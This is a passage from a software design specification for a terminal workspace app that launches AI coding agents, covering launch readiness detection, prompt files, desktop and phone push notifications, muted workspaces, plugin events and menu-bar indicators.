then the pane must still be there (`pane-exited`), nobody may have typed (`user-typed`), and
bracketed paste must be ON: the paste is `sendText(pane, prompt, { bare: true })`, one framed
paste with no Enter, so nothing in it can submit. A ready answer while 2004 is off pastes nothing
and keeps waiting; the timeout then says `no-bracketed-paste`. Success is `prefilled`.

**The shell coming back.** When the agent never starts (command not found), crashes, or is quit
at its trust dialog, the shell returns to its prompt and turns 2004 back on. The launcher notices
at once rather than at the end of the budget: a line editor turns 2004 off as it runs a line
(counted by the parser, `TerminalStateServiceImpl.bracketedPasteResets`, so an off and an on that
arrive in one write still count) and on only to read the next one, while an agent can only turn it
on while it holds the terminal. So once 2004 has been seen back on after such an off, a foreground
check that started after that and finds the shell in charge is `fallback` (`agent-exited`). A shell
without 2004 (bash 3.2) waits for the timeout.

FRESH means a sample read from the OS after the question was asked: the foreground reader never
answers an ask from a lookup that was already running when it was made (it waits for the next
batch), and nothing is cached.

**The timeout.** `fallback` with `no-bracketed-paste` when the agent had the terminal and never
asked for framed pastes (the last answer was `waiting: 'bracketed-paste'` with the agent in front,
or a ready answer found 2004 off); `no-session-start` when the agent had the terminal and the last
answer was still `waiting: 'session'`: Claude Code is running, but its SessionStart hook never
reached Kelpi (hooks not installed, §2.1), the one signal Claude's readiness waits for (codex's
rules are read off the screen and never wait for a session); `agent-exited` when the last
foreground answer that was an answer found the shell in charge; otherwise `timeout`.

**The cap.** The budget does not run while a trust dialog is up, so a dialog nobody answers would
hold the launch (its prompt, its listeners) forever. `AGENT_READY_MAX_WAIT_MS` after the line,
pauses included, the launch ends in `fallback` (`timeout`) whatever the predicate says.

**A pane that goes away (R7).** A pane closed while the spawn gate holds it never exits (the gate
drops the spawn), so the store is the witness: while anything is pending, every store change
checks the pane still exists (either lane); gone is `pane-exited`, as is a PTY exit. `failed`
before the line was typed, `fallback` after.

#### 6.5.2 Signals the launcher produces

What `AgentReadinessSignals` carries, and where each value comes from:

| signal | source |
|---|---|
| `modes.bracketedPaste` | `TerminalStateService.modes(pane)`, after `flush` |
| `modes.alternateScreen` | `TerminalStateServiceImpl.alternateScreen(pane)`: the emulator's active buffer is the alternate one (`VtModes` has no such flag, and adding one would make every switch a client broadcast) |
| `modeChangedAt` | the launcher's clock when it first saw each mode take its current value; null when it has not changed since the launch began |
| `sessionBound`, `sessionBoundAt` | the pane's `agentSessionID` in the store: bound when it is set to an id other than the one the pane had when the line was typed; `sessionBoundAt` is when the launcher first saw that, and is kept after an unbind (which the default predicate reads as `agent-exited`) |
| `foregroundIsShell` | the OS check above; an answer up to `AGENT_FOREGROUND_REUSE_MS` old is reused while waiting (an agent's start-up is a burst of chunks), never for the check before a paste; a check that fails counts as true; an answer taken before the line (the cap's) is dropped when the line is typed |
| `userInputSinceLaunch` | any input written into the pane since the line, other than the launcher's own and other than reports a terminal sends on its own (below) |
| `lastOutputAt` | the pane's last output since the line was typed |
| `holdingSince` | the launcher's memory of the predicate's stability window (above) |
| `screenText()` | `capture(pane, { scrollback: false })`, taken lazily, at most once per evaluation |

**Typed input.** Boot wraps the PTY manager it hands out (`withInputObserver`,
`packages/daemon/src/pty/input-observer.ts`), so every input path (a client's keystrokes and
mouse reports, `pane send` / `send-key`, a dropped file, a web-inspector paste, plugin terminals)
reports to the launcher before the bytes are written. A keystroke that sync input (terminal-panes
§8) mirrors into other panes is reported for each of them too: it lands in their input exactly
as if typed there. The terminal's own query replies and the
launcher's writes use the inner manager and are never reported. Input that consists only of
reports a terminal sends by itself does not count (`isTypedInput`): focus in/out, mouse reports
(SGR, X10, urxvt), device, cursor and kitty-flag replies, OSC and DCS answers, kitty key-release
events. Agents turn mouse tracking and focus events on as they start, and a mouse moving over the
new pane must not cost the user their prefill.

#### 6.5.3 The shipped readiness rules

`defaultAgentReadiness`, from a 43-run measurement of Claude Code 2.1.292 and codex 0.160.1
(each rule's evidence is restated in `launch.ts`). For both agents, in order: input since the
launch line abandons (`user-typed`); a session that bound and then unbound abandons
(`agent-exited`); the shell in the foreground waits.

- **Claude Code** waits for SessionStart (it arrives only after the trust dialog is accepted, and
  2004 is OFF at that instant), then is ready the first moment 2004 and the alternate screen are
  both on, or, for a renderer that never takes the alternate screen, once 2004 has held for
  `AGENT_READY_STABLE_MS` since SessionStart. The first 2004-on after launch is never the signal:
  Claude turns it on during its trust dialog and during an undrawn phase, and a paste then is lost.
  Without hooks installed (§2.1) no SessionStart arrives, so a Claude prefill always falls back,
  with `no-session-start` (the window's toast says to run `kelpi install-hooks`).
- **codex** never fires SessionStart before its first model turn, so it is read off the screen:
  2004 on, the alternate screen on, the composer glyph drawn and no trust dialog, all held for
  `AGENT_READY_STABLE_MS`.

Version-sensitive strings, kept as named constants so a reworded release is a one-line change:

| constant | text | version |
|---|---|---|
| `CLAUDE_TRUST_DIALOG_TEXT` | `Is this a project you created or one you trust` | Claude Code 2.1.292 |
| `CODEX_TRUST_DIALOG_TEXT` | `Trust this folder?` | codex 0.160.1 |
| `CODEX_COMPOSER_GLYPH` | `›` (U+203A), not followed by a numbered option | codex 0.160.1 |

A trust dialog is shown only for the first worktree of a repository the agent has never trusted
(worktrees inherit the main repository's trust). Claude's defaults to "No, exit", so nothing the
launcher writes after the launch line may carry an Enter: the prefill is one bracketed paste with
none, and nothing at all is written while a dialog is up. Pastes during a dialog are dropped by
both agents anyway, so the budget is paused while one is on screen (up to
`AGENT_READY_MAX_WAIT_MS` in all).

#### 6.5.4 Timings

| constant | value | meaning |
|---|---|---|
| `AGENT_SHELL_SETTLE_MS` | 2 s | quiet spell that means "at the prompt" for a shell without 2004 (core) |
| `AGENT_SHELL_PASTE_EDGE_MS` | 250 ms | under the zsh integration, how long after its first report the launcher waits for zle's `CSI ? 2004 h` before typing on the report alone (daemon) |
| `AGENT_SHELL_READY_CAP_MS` | 10 s | after the first output with no signal, the line is typed if the shell has the terminal, else `failed` (`timeout`) (core) |
| `AGENT_FIRST_OUTPUT_TIMEOUT_MS` | 30 s | a pane silent this long after the create is `failed` (`timeout`) (daemon) |
| `AGENT_READY_TIMEOUT_MS` | 10 s | the prefill budget from the line, paused during a trust dialog; the slowest measured launch was 0.92 s (core) |
| `AGENT_READY_MAX_WAIT_MS` | 10 min | the whole prefill wait from the line, trust-dialog pauses included, then `fallback` (`timeout`) (core) |
| `AGENT_READY_STABLE_MS` | 300 ms | every stability window in the shipped rules (core) |
| `AGENT_FOREGROUND_POLL_MS` | 250 ms | the wait is re-run at least this often (daemon) |
| `AGENT_DIALOG_POLL_MS` | 1 s | the same while paused at a trust dialog (daemon) |
| `AGENT_FOREGROUND_REUSE_MS` | 250 ms | a foreground answer this young is reused while waiting; equal to the poll, so a poll always asks afresh (daemon) |
| `FOREGROUND_CHECK_TIMEOUT_MS` | 1 s | bound on one OS foreground check (daemon) |
| `PROMPT_FILE_TTL_MS` | 24 h | prompt file sweep age (core) |

#### 6.5.5 Prompt files

`packages/daemon/src/agent-launch/prompt-files.ts`. A non-blank normalized prompt is written, in
both modes, before anything is created, to `<database directory>/prompts/<uuid>.txt` (a
`:memory:` daemon makes a private `mkdtemp` directory on its first write). The directory is made
0700 and forced back to 0700 on every write, and refused when it is not a real directory owned by
this user (`lstat`, so a planted symlink is refused, not followed); each file is created 0600 with
`wx`, so an existing name fails rather than being followed. A create that then fails removes its
file. Files are swept at `PROMPT_FILE_TTL_MS` at boot and on every write; the sweep reads entries
with `lstat` and deletes only regular files named `<uuid>.txt`, never following a link and never
touching anything else. A finished launch leaves its file for the sweep: a send-mode line re-run
from shell history still finds its prompt that day, and a fallback's `promptFile` stays readable.
Logs name the file, never the prompt.

#### 6.5.6 Who hears the outcome

The frame goes to the WS session that sent the create: `ReplyHandle.originClientID`, which
`WsReplyHandle` sets to the requesting session, or for a plugin view's request (run on an internal
session) to the window session hosting the view; the plugin-hook wrapper in
`packages/daemon/src/boot/dispatch.ts` passes it through. `SyncHub.sendToClient` delivers it when
that session is still open and past its hello. Otherwise (a control-socket create, i.e. the CLI,
or a window that has gone), `fallback` and `failed` are broadcast to every client with
`broadcast: true` (`createAgentLaunchDelivery`), and a success is not sent at all. What a window
does with the prompt (auto-copy only in the window that asked, within a minute of sending the
create, never for `daemon-stopping`) is shell-ui.md §10.1's.

#### 6.5.7 Stop, handoff and restart

The launcher is in memory only. `stop()` calls `abandonAll('daemon-stopping')` first, before any
PTY is killed and while the WS server can still carry frames; `handoff()` calls it before the WS
server closes. Every pending launch is reported then (`failed` before its line was typed,
`fallback` after, both with the prompt), and the launcher goes inert: the exits the stop causes
send no second frame, and a create that lands after it reports `failed` (`daemon-stopping`) at
once. The successor daemon knows nothing of it: a line never typed is never typed, an agent
already launched keeps running without its prefill, and the prompt files stay for the sweep. A
daemon that crashes reports nothing.

#### 6.5.8 Limits

- A command that `exec`s the agent (`exec claude`) replaces the shell, so the shell's own process
  group holds the terminal and a prefill always falls back (`agent-exited`); send mode and a plain
  launch are unaffected.
- At `AGENT_SHELL_READY_CAP_MS` a shell builtin reading the terminal (an rc file's `read`) looks
  like the shell at its prompt, and gets the launch line.
- A zsh under the integration whose rc files never let `precmd` report (they empty
  `precmd_functions`, or `exec` another shell) waits for the cap.
- Send mode hands the agent its prompt with one trailing space (see "Typing the line").
- Resume and restart (§6.1, §6.4) still type their own `claude --resume` / `codex resume`, not
  the configured commands.
- The plugin SDK's `createWorkspace` does not forward the three request fields.

---

## 7. Desktop notifications

### 7.1 Synthetic "waiting for input" (from `stop`)

On `agentStopped`, compute:

```
isFocused   = some client attends the pane: its document is visible, its WINDOW
              HAS FOCUS (#472, below), the pane's workspace is its active workspace,
              the pane is that workspace's focused pane, and the pane is on screen
isAppActive = any connected client is visible/focused     // multi-client rule,
                                                          // Compatibility rationale 2
hasBackgroundWork = backgroundTaskCount > 0

shouldNotify = (!isFocused || !isAppActive) && !hasBackgroundWork
shouldBounce = !isAppActive && !hasBackgroundWork
```

- **Attended means the window has focus** (#472). A visible document is not enough: Chromium
  flips `visibilityState` only on minimize, hide or full occlusion, so right after the user
  switches apps the Kelpi window still reads visible unless the next app covers it completely,
  and the `Stop` banner was skipped for exactly the turns that ended while they were gone. Each
  client now sends `window-focus-report {windowFocused}`, the daemon keeps it per session, and
  `attends()` refuses a session that reported `false`
  (`packages/daemon/src/ws/sync.ts:2045-2050`, `:3814-3827`). A client that never sends it (an
  older client, a phone) keeps today's rule, and so does `null`, so there is no protocol bump.
  It is its own message rather than a field of the visibility report on purpose: a visibility
  report also re-asserts the client's active workspace, which opens a collapsed parent group
  (§WS-112), and a Cmd-Tab must not open the sidebar. A daemon older than the message drops an
  unknown client message type silently, so a new client changes nothing there either. The client's signal
  (`reportedWindowFocus`, `packages/client/src/state/activation.ts:65-92`):
  - **Inside the Electron shell**, the relayed `shell-activation` for that window, which is the
    OS window focus (`BrowserWindow` focus and blur, `packages/shell/src/main.ts:888-913`). DOM
    focus would be wrong there: a native web pane is a sibling `WebContentsView`, so clicking
    into one blurs the page and turns `document.hasFocus()` false while the user never left
    Kelpi. The keyless test-lane window, which never gets OS focus, reports itself active on
    every connect (`packages/shell/src/audit-window.ts` ▸ `auditWindowReportsActive`), so the
    scenario and audit lanes keep today's rule; `harness.blur()` changes nothing here, and the
    lanes make a pane unattended by hiding the app or by focusing another pane, as before.
  - **In a plain browser**, the page's window focus: `focus` / `blur`, read back through
    `document.hasFocus()` a task after a blur, so focus moving into one of the page's frames (a
    plugin view) still counts as focused. From the page's own blur to its next focus,
    while the page is visible, `hasFocus()` is polled every second, because once focus is in a
    frame the page hears nothing when the user leaves from it or comes straight back into it;
    a hidden page stops polling and starts again when shown
    (`packages/client/src/state/window-focus.ts`). An untargeted `shell-activation` (a harness
    standing in for a shell) can also clear it.
  - **On a phone**, nothing: its visibility already says whether it is looked at.

  `isAppActive` and the bounce are unchanged: a visible but unfocused window still counts as
  an active app, so the dock does not bounce for it. Known gap: the daemon relays
  `shell-activation` without remembering it, so a page that connects after its shell already
  stated the window's activation (a reload while the window is in the background) assumes it
  is focused until the next focus or blur, which is the rule before #472.
- If `shouldNotify`: post a notification with **title = pane title ?? workspace
  name**, **body = "Agent is waiting for input"**, tagged with (paneID, workspaceID).
- If `shouldBounce`: request user attention (macOS dock bounce, informational —
  bounces once). Web client equivalent: a one-shot attention signal (e.g. title
  flash / favicon pulse) when the client tab is unfocused.
- The background-work suppression exists to kill the notification churn from the
  repeat Stops that fire as each background unit completes (issues #215, #220).
- A banner that goes out (not a suppressed one, not a muted one) sets the pane's
  `bannerSinceRun` (§5.11), which is what keeps Claude's `idle_prompt` about the same turn from
  posting a second one (§7.2).

### 7.2 Agent-authored notification (from `notification`)

State routes through the stop transition (§5.3). The notification itself is posted
when `!isFocused || !isAppActive` — **without** the background-work suppression:
even mid-background-work, the agent's own message may be an actionable permission
prompt. Title/body come from the wire (`title ?? "Agent"`, `body ?? ""`). No dock
bounce on this path.

**Types that wait on nobody** (`auth_success`, `quota_auto_resume_fired`, `plugin_notification`
and the rest of §5.3's list) post under the same rule and change no status, so a running pane
stays running.

**`idle_prompt` (#472).** Claude's "Claude is waiting for your input" arrives about 60 s after a
turn ended unanswered, and before #472 it was a second banner, with sound, after Kelpi's own
`Stop` banner (they share the `kelpi-<paneID>` tag, so Notification Center kept one, but macOS
showed and sounded both). Now it is only a candidate when the pane is still `waitingForInput`
and `bannerSinceRun` is false (§5.3, §5.11), and then the matrix above decides as usual. So a
turn that ended while the user looked at it (the `Stop` banner suppressed) and that they then
walked away from gets one reminder; a turn whose `Stop` banner went out gets none; a pane they
acknowledged gets none. On a `running` pane it is the turn's end (a missed `Stop`) and posts as
before.

### 7.3 Error (from `error`)

Always posts — focused or not, app active or not. Title `"Agent Error"`, body =
the wire `message` (`"Unknown error"` default).

### 7.4 Terminal OSC desktop notifications (OSC 9 / 99 / 777)

A separate entry point (terminal escape sequences from any program in the pane;
`packages/daemon/src/handlers/app/osc-notifications.ts`). Suppressed only when the pane
is attended (§7.1's `isFocused`, window focus included) AND the app is active; otherwise posted with the
OSC-provided title (falling back to `pane.title ?? workspace name`; OSC 9 carries no
title of its own) and body, tagged with both paneID and workspaceID and the
`kelpi-<paneID>` dedup key (`osc-notifications.ts:54-63`), so clicking it navigates
like an agent notification. Unknown pane → ignored.

### 7.5 Notification mechanics

- **Identifier / dedup**: every notification for a pane uses the identifier
  `kelpi-<paneID>` — a newer notification for the same pane replaces the older one.
- **Category/actions**: two buttons, **Open** then **Dismiss** (does nothing), in that
  order; the Electron shell builds the pair once (`packages/shell/src/notify.ts`) and
  cannot style Dismiss destructively (an Electron action has a type and a text and
  nothing else). macOS shows the first action as a button and the rest behind the
  "more" affordance, so the order is what the app controls.
- Notifications are shown even when the app is in the foreground (banner + sound);
  suppression is decided at the call sites above, not by the presenter.
- **Open / default click**: requires both `paneID` and `workspaceID` in the
  payload; activates the app, switches to that workspace, and focuses that pane.
- **One presenter per client** (#363): inside the Electron shell, its main process posts
  every notification natively from its own status connection
  (`packages/shell/src/status.ts`), and the page in the shell window runs without a
  notification manager (`packages/client/src/main.tsx`, `notifications: null`). The shell
  grants that page the `notifications` permission, so before #363 the renderer posted a
  Web Notification for the same broadcast and macOS showed two banners for every waiting,
  agent and OSC notification. A browser tab keeps its manager, since there it is the only
  presenter. The cost: while the shell's status connection is reconnecting, the shell
  window posts nothing.
- **Removal**: Kelpi never sends a retraction message: the daemon publishes a
  notification and nothing else (`packages/shell/src/agents.ts:443-452`). The two
  presenters withdraw on different triggers. The Electron shell closes the native
  `kelpi-<paneID>` toast when that pane **leaves the waiting set** (any status change
  away from `waitingForInput`, `clearPaneStatus` included; `noLongerWaitingPanes` in
  `packages/shell/src/status.ts:583-591`), so a toast on a pane that is already `idle`
  (an OSC toast on a plain terminal, §7.4) is not closed by visiting it. The browser
  client instead calls `clear(paneID)`
  (`packages/client/src/state/notifications.ts:187-195`) from its focus report the
  moment the user focuses the pane, unconditionally and before the 600 ms dwell
  (`packages/client/src/state/bridge.ts:390-391`).
- **Permission**: the browser client asks on the first `pointerdown` in the window
  (browsers grant only from a user gesture; `packages/client/src/App.tsx:619-627`) and
  posts in-app toasts until granted. Not on a phone, which asks from the switch in its
  Settings' Notifications section instead (§7.8). The Electron shell needs no permission request:
  `Notification.isSupported()` is the only gate (`notify.ts:26-30`).
- Suppression is decided in the daemon (`packages/core/src/agent/notifications.ts`,
  fed by client focus/visibility reports), which simply does not broadcast a
  notification a client should not show; everything that arrives at a client is
  rendered.

### 7.6 Muted workspaces

A workspace can be **muted** (`WorkspaceState.muted`, persisted, default `false`;
workspace-feature.md §1.9). It exists for the conductor pattern: an agent that fans out
workspaces full of interactive sub-agents (`kelpi workspace create --muted --worktree …`)
would otherwise bury the one notification that matters, the conductor's own, under its
children's.

- **The rule.** `notificationDecision` takes the pane's workspace `muted` flag and returns
  `observersOnly = muted` beside the unchanged `shouldNotify` / `shouldBounce` matrix of
  §7.1 to §7.4. The matrix still answers *whether an event exists*; `observersOnly` answers
  *who hears it*. Both callers (`handlers/app/events.ts` for §7.1 to §7.3,
  `handlers/app/osc-notifications.ts` for §7.4) add `muted: true` to the `notification` and
  `attention-request` broadcasts of a muted workspace, and to nothing else. There is no
  second check anywhere.
- **Who hears it.** The sync hub hands every broadcast to plugin observers first
  (`daemon.notification`, `daemon.attention-request`) and then drops a `notification` or
  `attention-request` carrying `muted: true` before its per-session loop
  (`packages/daemon/src/ws/sync.ts`). So no such message reaches a window session: the
  Electron main process's status socket, the renderer, a browser and the phone alike. That is
  no banner, no sound, no dock bounce and no title flash, from one place. Plugins still
  receive both events with `muted: true`, so a conductor plugin can react to its muted
  children. That includes plugin **views**: the plugin service republishes
  `daemon.notification` to every session as a `plugin-event`, so a view sees the payload and
  must honour `muted`, never echoing it through `ui.showNotification` / `ui.notify`
  (plugins.md, State and events).
- **Errors too.** Muting silences `error` events in the workspace, which §7.3 otherwise
  always posts, including for the pane the user is looking at: the conductor reads a
  child's state through its pane status, not through a banner.
- **What mute keeps.** Pane status is untouched (`kelpi pane list --json` still reports
  `waitingForInput`), and so are the pane header badge and the sidebar row's status dot.
  The row adds a bell-slash icon (shell-ui.md §5.3). A muted workspace's waiting panes
  leave the attention counts, §8.1 and §9.3, but the quit gate still counts them (§10).
- **Toggling.** `kelpi workspace mute <name-or-id> [--off | --toggle]`, the row menu's
  "Mute Notifications", the Inspector checkbox, the palette's "Mute / Unmute Workspace
  Notifications", `workspace create --muted` and the New Workspace sheet's checkbox. The
  daemon decides each event synchronously, so a change applies to the next event; a banner
  already posted stays until its pane leaves the waiting set (§7.5's removal).
- **Moves.** The decision reads the pane's *current* workspace, so a pane moved into or out
  of a muted workspace follows its new home from the next event.
- **Remote and older peers.** The flag lives on the daemon that owns the workspace, and
  that daemon decides. An older client ignores `muted` and never receives a muted event,
  but its footer and favicon still count the workspace's waiting panes. A new client
  reading an older daemon treats every workspace as unmuted.

### 7.7 Plugin events (`agent.event`, #387)

Every hook line the daemon applies publishes exactly one plugin event, `agent.event`
(`packages/daemon/src/handlers/app/agent-events.ts`). It is separate from the notification
matrix above: it fires whether or not §7.1 to §7.3 show anything, so the focused pane of an
active window, a muted workspace and a pane whose status did not change all produce one.
Any applied lifecycle verb publishes one, including a plugin's own `api.agents.*` calls, so a
plugin that answers an event by calling `agents.notify` loops.

- **When.** Built right after `ctx.store.dispatch`, from the state that line left, so
  `panes.list` agrees with it unless a later line has changed the pane since. A line's §4.2
  dual-fire session-start runs right after its primary message, so the primary's event is held
  for it: once the dual-fire has applied, the event is rebuilt from that state and goes out
  (or it goes out as built on the next microtask when the line has none). The dual-fire
  publishes nothing of its own (`control/dual-fire.ts` marks it), which keeps it at one event
  per `kelpi event` call, and the event's `sessionID` and `agent` already include what the
  dual-fire bound. A later line in the same socket chunk (a `pane-close`, say) cannot change
  or drop an event already built, and its dual-fire completes only its own line's event
  (`control/dual-fire.ts` remembers which primary each was synthesized from), so a `ping`
  carrying the pane's `session_id` lets a held `stop` go out as built first.
- **Not for.** A pane `agentEventsMuted` covers (a restart of old terminals, #372), an unknown
  pane, or a pane no workspace owns: the same early returns as the state change. Nor for
  `resume` (#483), the one lifecycle verb that publishes none: it fires on every tool call and
  is the same turn carrying on, so an event for it would be noise, and a new kind would be one
  more thing every plugin has to ignore. The status it changes reaches plugins as
  `state.changed`'s `agent-status-changed`, like any status change.
- **Who hears it.** It goes out through the plugin service's event bus
  (`AppDeps.emitAgentEvent`, `PluginService.emitDaemonEvent`). It is not a daemon broadcast, so
  it never surfaces as `daemon.agent-event`; it rides the `plugin-event` frame every window
  session receives, like every plugin event, and only plugin backends and views consume it.
  The SDK's `agents.onEvent(listener)` wraps `events.on('agent.event')`.
- **Payload.** `{ type, paneID, workspaceID, agent, sessionID?, status, notificationType?,
  title?, body?, message?, lastAssistantMessage?, lastAssistantMessageTruncated?,
  transcriptPath?, backgroundTasks?, toolName?, behavior?, provider?, muted? }`. `type` is the
  wire verb. `behavior` and `provider` ride only on `permission-request` (#388, below). `agent`,
  `sessionID` and `status` are the pane's after the event (`agent` falls back to `claude`).
  The optional keys are present only when the wire message carried them (§3, "Hook fields
  for plugins"): `title` / `body` on `notification` (with the decoder's defaults), `message`
  on `error`, `backgroundTasks` only when greater than 0. `muted: true` follows §7.6's rule
  for `daemon.notification`; the key is absent otherwise.
- **`transcriptPath` is the hook's, as sent.** The event carries the line's `transcript_path`
  unchanged, whether or not the daemon kept it. The daemon keeps it on the pane as
  `agentTranscriptPath` only after §1.5's checks against the session the same line reported
  (and a valid one is replaced by a new `session-start`'s and cleared with the id by a matching
  `session-end`); it never sends the stored path to a client, which sees only `transcript`.
- **`permission-request` (#388).** Every permission decision (allow, deny or abstain,
  including the timeout, error and malformed fallbacks) publishes one event after the reply,
  with `toolName`, `behavior`, `provider` (absent when none was asked) and `message` (deny
  only) on top of the common fields; `status` is the pane's current one, since the verb
  changes no state. It never carries `toolInput`. An unknown or unowned pane (`ok:false`) and
  a pane `agentEventsMuted` covers publish none, as above. `behavior` is the daemon's answer
  as Claude got it: when the decision arrives after the CLI left (its 3.5 s guard fired, so
  Claude kept its prompt), the event says `abstain`, still naming the provider, and drops any
  `message`.

---

### 7.8 Phone push (Web Push)

A phone whose page is closed, in the background or locked has no socket to hear a
`notification` on, so the daemon also pushes each one to the phones registered with it
(`packages/daemon/src/push/`). The client half is phone-ui.md "Notifications".

- **What is pushed.** Exactly the `notification` broadcasts that leave `ws/sync.ts`
  `broadcast` with a pane and a workspace: after the §7.1 to §7.4 matrix and after §7.6's
  mute rule, so a muted workspace pushes nothing and an `attention-request` is never pushed.
  The payload is `{ v: 1, kind, title, body, tag, host, workspaceID, paneID }`, where `tag` is
  the `kelpi-<paneID>` dedupe key (the phone replaces per pane, as §7.5 does) and `host` is the
  phone's own key for this host, echoed from its registration. A long body is cut to fit one
  4 KB record; the routing never is.
- **What an agent's push says** (`push/words.ts`). The `title` and `body` of a §7.1 to §7.3
  notification are the push's own; the broadcast, and so every window's banner, keeps the
  event's. The hook handler hands them over beside the broadcast (`BroadcastOptions.push` in
  `seams.ts`: the pane's agent kind, and what an open permission prompt asks), and `broadcast`
  builds the words once, so the 30 s second look below re-sends the same ones.
  - `title`: the workspace's name, looked up by id when the push is built; "parent › child"
    for a nested workspace while that fits in 40 characters (`PUSH_TITLE_MAX`), else the
    child's name alone, because the child's name says which workspace is asking. A workspace
    already gone keeps the event's title.
  - `body` of a `permission_prompt` notification: what the prompt asks, when Claude's
    PermissionRequest reached the daemon for it and it is still open (§5.11).
    `permission-request` turns the tool and its input into a sentence (`promptAsk`: "Claude
    wants to run <command>", "wants to edit <path>", "asks: <question>", "wants to use <tool>"
    for any other tool), a command on one line and cut at 160 characters, a path relative to
    the request's `cwd` and cut from its start at 80. Only that sentence is kept, beside the
    open prompt in the turn memory (`AgentTurns.asked`), and it goes when the prompt closes.
    The latest request wins, and only a `permission_prompt` notification uses it: a pane with
    no `resume` hook keeps an answered prompt open until the turn ends, and a later
    notification of another type must not be described as that prompt. With no request heard,
    the body is Claude's own text.
  - `body` otherwise: a finished turn's is "<Agent> is waiting for input", an error's "<Agent>
    stopped with an error: <message>" ("Agent Error: <message>" when the agent is unknown), any
    other agent notification's its own, with the event's title in front when the body does not
    name it (Codex's "Approval requested: Bash" becomes "Codex: Approval requested: Bash").
  - A notification without those facts (§7.4's OSC, a csv save failure) is pushed with its own
    title and body.
- **Who is skipped.** A phone whose connection to this daemon is open, has said its page is on
  screen (`push-presence`, or `push-subscribe`'s `visible`) and has sent anything in the last
  45 s. The silence rule is for iOS, which keeps a suspended web app's TCP connection open with
  nothing behind it. Everyone else registered gets the push, including while the Mac's window
  is in front: only a client showing that very pane suppresses a notification (§7.1). A phone
  skipped this way is looked at again 30 s later: if none of its connections has said anything
  since (a phone locked before its "hidden" report got out), it gets the push then. A page
  really on screen repeats its presence every 20 s, so it never does.
- **Registration.** WS-only verbs, open to paired devices (a phone is one):
  `push-subscribe {endpoint, p256dh, auth, vapid_public_key, vapid_private_key, host,
  visible?}`, `push-unsubscribe {endpoint}`, and `push-test` (a test notification to this
  connection's subscription, now, whoever is looking). The fire-and-forget
  `push-presence {visible}` message carries the page's visibility. A phone sends
  `push-subscribe` on every connect, which is also how the daemon learns which connection is
  that phone's.
- **The VAPID key is the phone's.** A subscription is bound to one application server key and
  a phone shows several hosts, so the phone mints the pair and gives every host the same one.
  The private key lets a host push to that phone's subscription and nothing else.
- **Storage.** `<data dir>/push.json` (`KELPID_PUSH_PATH`), 0600, written only by the daemon.
  Each entry keeps a fingerprint of the credential its session presented (a hash of the asset
  credential, so the file admits nothing itself); revoking that device drops the entry (on the
  registry change, and again before any send). A push service's 404 or 410 drops it too. Keys
  are checked to the byte when registered (an uncompressed P-256 point, a 16-byte secret, a
  VAPID pair that signs), so nothing that could never be sent to is stored.
- **Delivery.** RFC 8291 `aes128gcm` encryption and an RFC 8292 VAPID JWT (`sub` is the
  project page, which Apple requires), on `node:crypto` (`push/webpush.ts`, checked against
  RFC 8291 Appendix A). `Urgency: high`, a 4 h TTL, and a `Topic` derived from the tag so a
  push service holding messages for an offline phone keeps only the newest per pane. Failures
  are logged with the push service's origin only: an endpoint URL is a capability. Redirects
  are refused, and one VAPID header is reused per push service for an hour (Apple asks for no
  more often).
- **Pacing.** A PTY can print OSC 9 in a loop, so each phone has a queue: one push in flight,
  the newest per pane, a pane's next push at least 5 s after its last, and everything held for
  a 429's or 503's `Retry-After` (30 s when it names none).
- **Not done.** Nothing is withdrawn from a phone when a pane stops waiting elsewhere (a
  silent push would cost an iOS subscription); the phone clears a pane's notifications when it
  shows that pane. Every kind is pushed to every registered phone: a phone that turned
  finished turns off ("When an agent finishes", phone-ui.md "Notifications") shows an
  `agent-waiting` push quietly, because its service worker may not drop one. Skipping them
  here would need `push-subscribe` to carry that choice and `deliver` to honour it.

## 8. External indicators (menu bar + dock)

A single imperative refresh (`updateExternalIndicators`) recomputes everything;
it fires on every lifecycle event, manual override, chrome-theme change, and app
activation. Semantics:

### 8.1 Aggregation

Walk **all workspaces × visible panes** (parked panes are NOT included here,
unlike the quit/delete gates; `packages/shell/src/agents.ts`, and the web client's
`packages/client/src/chrome/favicon.ts` for the same two numbers):

- `totalWaiting` = panes with `waitingForInput` in **unmuted** workspaces (§7.6)
- `mutedWaiting` = panes with `waitingForInput` in muted workspaces: never an attention
  signal, but the tray rows list them and the quit gate counts them
- `totalRunning` = panes with `running`
- `items` = one row per non-idle pane: `{ workspaceName, workspaceColor,
  paneTitle: pane.title ?? "Shell", paneID, workspaceID, status }`

### 8.2 Menu-bar icon (macOS; web port: a compact global indicator)

- Terminal glyph, 18×18. Overlay a 6 px dot in the top-right corner:
  **waiting > 0 → waiting color** (waiting wins over running); else
  **running > 0 → running color**; else no dot (icon renders as a template/plain).
- Colors are the resolved chrome-theme `statusWaiting` / `statusRunning`, resolved
  against the OS appearance (the menu bar lives in the OS theme, not the app theme).
- A daemon that is not reachable outranks both: the tray shows a `disconnected` dot in
  the inactive colour (`trayIndicator`, `packages/shell/src/agents.ts:302-310`;
  `packages/shell/src/icon.ts`). Nothing is knowable about agents until it reconnects.

### 8.3 Menu-bar popover

The tray icon opens a native menu (Electron `Tray` + `Menu`), not a custom popover;
the rows are derived in `trayMenuRows` (`packages/shell/src/agents.ts:386-418`) and
wired in `packages/shell/src/status.ts`:

- Daemon unreachable: one disabled row `Daemon not reachable` (and the icon shows the
  `disconnected` dot, §8.2).
- Empty state: one disabled row `✓  All clear`.
- Otherwise, per workspace with non-idle visible panes, sorted by name: a disabled
  header `<marker> <workspace name> - <W> waiting, <R> running` (marker `◉` when the
  workspace has any waiting pane, else `●`: waiting wins, as §8.2), with ` (muted)`
  appended for a muted workspace (§7.6), whose counts stay listed; then one clickable
  row per non-idle pane, indented, `<glyph>  <title>` (`◉` waiting / `●` running;
  title = `pane.title ?? label ?? "Shell"`, middle-truncated at 40 characters so the
  command head and the argument tail both survive), sorted by title. No animation and
  no workspace colour dot: a native menu item is text plus an optional image, so the
  pulsing halo becomes the `◉`/`●` distinction and the counts move onto the header.
- Clicking a pane row: raise the window, then ask the daemon to reveal the pane
  (`reveal-request`) so this window's client switches workspace and focuses the pane
  last (the same sequence a clicked notification uses; §8.5 ordering is the client's
  job).
- A separator and the tray's standing rows (Show Kelpi, Quit Kelpi) follow.
- The menu is rebuilt on every count change and on connect/disconnect.

### 8.4 Dock badge (web port: tab badge / title count)

- `waiting > 0` → badge label = the waiting count (number as string)
  (`dockBadgeLabel`, `packages/shell/src/agents.ts:298`; the web client folds the same
  count into `document.title`, `packages/client/src/chrome/favicon.ts`).
- else → no badge.
- The count is §8.1's `totalWaiting`, so a muted workspace's waiting panes never badge,
